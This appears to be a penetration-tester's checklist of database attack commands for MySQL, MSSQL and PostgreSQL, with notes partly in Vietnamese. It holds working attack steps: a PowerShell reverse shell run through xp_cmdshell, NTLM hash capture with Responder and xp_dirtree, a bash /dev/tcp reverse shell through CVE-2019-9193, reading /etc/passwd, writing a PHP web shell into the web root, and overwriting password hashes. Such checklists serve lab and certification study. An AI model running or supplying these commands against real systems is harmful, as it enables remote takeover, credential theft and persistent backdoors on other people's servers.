- mysql
    - case - 1
	    - [ ] `mysql -u root -p'root' -h 192.168.50.16 -P 3306 --skip-ssl-verify-server-cert`
	    - [ ] `mysql -h 192.168.105.186 -u BitForgeAdmin -p --skip-ssl`
	    - [ ] `select version();`
	    - [ ] `select system_user();`
	    - [ ] `show databases;`
	    - [ ] `use database-name;`
	    - [ ] `show tables;`
	    - [ ] `use table-name;`
	    - [ ] `select * from table-name\G`
	    - [ ] `UPDATE <table-name> SET password='<password-hash>' WHERE user_id='<user-ở-cột-user_id>';`
	          nếu cho phép chỉnh sửa password hoặc hash
	    - [ ] `cat /etc/mysql/mariadb.conf.d/50-server.cnf`
		- [ ] `cat /etc/mysql/my.cnf`
	- Case - 2
		- [ ] nếu không có mysql client
		- [ ] `php -r '$pdo = new PDO("mysql:host=127.0.0.1;dbname=Magic", "theseus", "iamkingtheseus"); foreach ($pdo->query("SHOW TABLES") as $row) { echo $row[0] . PHP_EOL; }'`
		- [ ] `php -r '$pdo = new PDO("mysql:host=127.0.0.1;dbname=Magic", "theseus", "iamkingtheseus"); print_r($pdo->query("SELECT * FROM login")->fetchAll(PDO::FETCH_ASSOC));'`
	
- mssql
    - [ ] `impacket-mssqlclient Administrator:Lab123@192.168.50.18 -windows-auth`
    - Case - 1
	    - [ ] `EXECUTE sp_configure 'show advanced options', 1;`  
	        `RECONFIGURE;`  
	        `EXECUTE sp_configure 'xp_cmdshell', 1;`  
	        `RECONFIGURE;`  
	        `EXECUTE xp_cmdshell 'whoami';`
	    - [ ] `EXECUTE xp_cmdshell`  
	        `EXEC xp_cmdshell 'powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient(\"192.168.x.x\",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"';`
	- Case - 2
		- [ ] `SELECT name FROM master.dbo.sysdatabases;`
		- [ ] `USE <database>`
		- [ ] `enum_impersonate`
		- [ ] `enum_logins`
		- [ ] `exec_as_login <User>`
		- [ ] `SELECT TABLE_SCHEMA, TABLE_NAME FROM INFORMATION_SCHEMA.TABLES;`
		- [ ] `SELECT * FROM <databaseName>.INFORMATION_SCHEMA.TABLES;`
		- [ ] `select * from <Table-Name>`
	- Case - 3
		- [ ] Step - 1
			- [ ] `sudo responder -I tun0 -wv`
			- [ ] `xp_dirtree \\<Attacker-IP>\share`
		- [ ] Step -2
			- [ ] password -> ntlm hash
			- [ ] `python3 -c 'import hashlib; print(hashlib.new("md4", "Password123".encode("utf-16le")).hexdigest())'`
		- [ ] Step -3
			- [ ] `SELECT SUSER_SID('<Domanin>\Domain Users');`
			- [ ] `python3 decode_domain_sid.py`
		- [ ] Silver Tickets
- postgresql
	- [ ] `psql -h <target-ip> -U postgres -d postgres -p <port>`
	- [ ] `SELECT version(); SELECT current_user;`  
	- [ ] `SELECT usesuper FROM pg_user WHERE usename = current_user;`
	CVE-2019-9193 (Postgres 9.3–11, superuser)
	- [ ] `DROP TABLE IF EXISTS cmd_exec;`  
    - [ ] `CREATE TABLE cmd_exec(cmd_output text);`  
    - [ ] `COPY cmd_exec FROM PROGRAM 'id';`  
    - [ ] `SELECT * FROM cmd_exec;`
	Or run a reverse shell directly (superuser):
	- [ ] `COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/<LHOST>/4444 0>&1"';`
	Read / write files
	- [ ] `SELECT pg_read_file('/etc/passwd');`  
    - [ ] `COPY (SELECT '<?php system($_GET["cmd"]); ?>') TO '/var/www/html/s.php';`
